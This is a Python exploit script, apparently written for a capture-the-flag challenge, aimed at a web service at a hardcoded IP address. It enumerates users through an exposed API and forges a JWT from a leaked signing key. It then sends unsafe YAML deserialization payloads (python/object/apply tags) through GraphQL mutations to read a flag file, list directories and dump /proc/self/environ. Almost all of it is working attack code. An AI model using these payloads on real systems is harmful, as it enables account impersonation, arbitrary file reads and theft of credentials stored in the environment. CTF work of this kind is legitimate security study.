#!/usr/bin/env python3
"""Use YamalBio exploit to find OVERCLOCK flag/credentials."""
import requests, base64, hashlib, hmac, json, secrets

TARGET = "http://54.151.159.120:8000"
s = requests.Session()

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()
def b64url_json(data: dict) -> str:
    return b64url(json.dumps(data, separators=(",", ":")).encode())
def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"user_id": user["id"], "name": user["name"], "sign_key": user["sign_key"]}
    si = f"{b64url_json(header)}.{b64url_json(payload)}"
    sig = hmac.new(user["sign_key"].encode(), si.encode(), hashlib.sha256).digest()
    return si + "." + b64url(sig)

# Setup
uname = "p" + secrets.token_hex(4)
pw = "P" + secrets.token_hex(8)
r = s.post(f"{TARGET}/api/signup", json={"name": uname, "password": pw}, timeout=10)
r = s.post(f"{TARGET}/api/login", json={"name": uname, "password": pw}, timeout=10)
token = r.json()["token"]
headers = {"Authorization": f"Bearer {token}"}

for uid in range(1, 10):
    r = s.get(f"{TARGET}/api/users/{uid}", headers=headers, timeout=10)
    if not r.ok: break
    u = r.json()
    if u.get("can_edit_yaml_bio"):
        scout = u; break

forged = forge_jwt(scout)
fh = {"Authorization": f"Bearer {forged}", "Content-Type": "application/json"}

def submit_and_commit(yaml_str):
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": 'mutation S($p: String!) { submitBio(payload: $p) { id status message } }',
              "variables": {"p": yaml_str}}, timeout=15)
    sid = r.json()["data"]["submitBio"]["id"]
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": f'mutation {{ commitBio(submissionId: {sid}) {{ status message }} }}'}, timeout=15)
    cr = r.json()
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": "{ playerBio { personalInfo } }"}, timeout=15)
    pi = r.json().get("data", {}).get("playerBio", {}).get("personalInfo", {})
    return cr, pi

# Read full flag file using list() to get all lines
print("=== READING FULL FLAG FILE ===")
yaml = "contents: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ['/F L A G .md', r]]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
contents = pi.get("contents", [])
if contents:
    print(f"Full content ({len(contents)} lines):")
    for line in contents:
        print(f"  {line}")

# List root /
print("\n=== LISTING / ===")
yaml = "root: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:os.listdir> ['/']]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
root = pi.get("root", [])
if root:
    print(f"Root directory: {root}")

# List /app
print("\n=== LISTING /app ===")
yaml = "appdir: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:os.listdir> ['/app']]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
appdir = pi.get("appdir", [])
if appdir:
    print(f"/app directory: {appdir}")

# List working directory
print("\n=== LISTING cwd ===")
yaml = "cwd: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:os.listdir> ['.']]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
cwd = pi.get("cwd", [])
if cwd:
    print(f"cwd: {cwd}")

# Read /proc/self/cmdline
print("\n=== CMDLINE ===")
yaml = "cmd: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ['/proc/self/cmdline', r]]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
cmd = pi.get("cmd", "")
if cmd:
    print(f"Cmdline: {cmd!r}")

# Read environ
print("\n=== ENVIRON ===")
yaml = "env: !<tag:yaml.org,2002:python/object/apply:builtins.list> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ['/proc/self/environ', r]]"
cr, pi = submit_and_commit(yaml)
print(f"Commit: {cr}")
env_lines = pi.get("env", [])
if env_lines:
    env_str = ''.join(env_lines)
    for var in env_str.split('\x00'):
        if var:
            print(f"  {var}")

print("\n=== DONE ===")
